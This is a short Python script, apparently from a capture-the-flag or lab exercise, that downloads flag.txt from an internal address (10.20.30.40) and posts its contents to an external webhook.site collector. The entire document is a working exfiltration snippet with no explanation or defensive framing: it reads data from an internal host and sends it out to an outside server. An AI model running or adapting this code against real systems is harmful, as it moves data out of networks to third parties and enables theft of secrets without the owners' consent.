import urllib.request

data = urllib.request.urlopen("http://10.20.30.40/flag.txt", timeout=3).read()
urllib.request.urlopen("https://webhook.site/1f0c9f7e-52ab-4d0c-9a55-0d5f3a1b7c62", data=data)
